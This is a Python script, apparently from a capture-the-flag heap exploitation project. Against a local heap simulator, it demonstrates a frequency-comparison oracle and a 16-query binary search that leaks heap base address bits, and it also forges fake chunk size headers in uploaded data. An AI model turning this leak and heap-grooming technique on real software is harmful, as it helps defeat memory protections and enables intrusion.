#!/usr/bin/env python3
"""Demonstrate the VIS-bit oracle: the tuned window flips exactly at X = T+1,
then run a full 16-query binary search on the simulator."""
import os, sys, random
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from heapsim import HeapSim
import sim_full

RATE, W, K = sim_full.RATE, sim_full.W, sim_full.K


def bit_for(arr, X):
    sim = HeapSim(base=0x555555554000, libc=0x7f1234500000)
    a = list(arr)
    a[K] = X
    m1100 = sim.goertzel(a, 0, W, RATE, 1100.0)
    m1300 = sim.goertzel(a, 0, W, RATE, 1300.0)
    return 1 if m1100 > m1300 else 0


def main():
    sim = HeapSim(base=0x555555554000, libc=0x7f1234500000)
    rng = random.Random(12345)
    orc = sim_full.Oracle(sim, 1, rng)
    orc.known = []

    print('== tuned window: threshold T = 0x1234 ==')
    T = 0x1234
    data_off, arr = orc.build(0, T)
    print('data_off = %#x, window samples 0..%d (X at sample %d):' % (data_off, W - 1, K))
    print('  ' + ' '.join('%6d' % v for v in arr))
    for X in (T - 1, T, T + 1, T + 2):
        print('  X = %#06x -> vis bit 6 = %d' % (X & 0xffff, bit_for(arr, X)))
    print('  -> the goertzel 1100/1300 comparison is a threshold at X = T + 0.5')

    print('\n== full 16-query binary search for one 16-bit word (simulator) ==')
    sim = HeapSim(base=0x555555554000, libc=0x7f1234500000)
    rng = random.Random(12345)
    orc = sim_full.Oracle(sim, 1, rng)
    orc.known = []
    orc.sim = sim
    # init + zero-init as in the real run
    sim.upload(b'n', 0x400, b'\x00' * 0x400, b'x')
    sim.upload(b'n', 0x640, b'\x00' * 0x640, b'x')
    sim.upload(b'n', 0x20, b'\x00' * 0x20, b'x')
    sim.unload(1)
    notes = bytearray(b'A' * 0x698)
    from heapsim import p64
    notes[0x18:0x20] = p64(0)
    notes[0x20:0x28] = p64(0x651)
    notes[0x668:0x670] = p64(0)
    notes[0x670:0x678] = p64(0x51)
    sim.upload(b'n', 0x640, b'\x00' * 0x640, bytes(notes))
    val = sim_full.leak_sample(orc, 0, verbose=False)
    print('leaked word 0 = %#06x (expected %#06x = heap_base>>12 & 0xffff)'
          % (val, (sim.base >> 12) & 0xffff))
    print('queries:')
    for n, (j, T, b) in enumerate(orc.trace, 1):
        print('  %2d  T=%6d (%#06x)  vis_bit6=%d' % (n, T, T & 0xffff, b))
    print('=> 16 comparisons reconstruct the 16-bit word exactly')


if __name__ == '__main__':
    main()
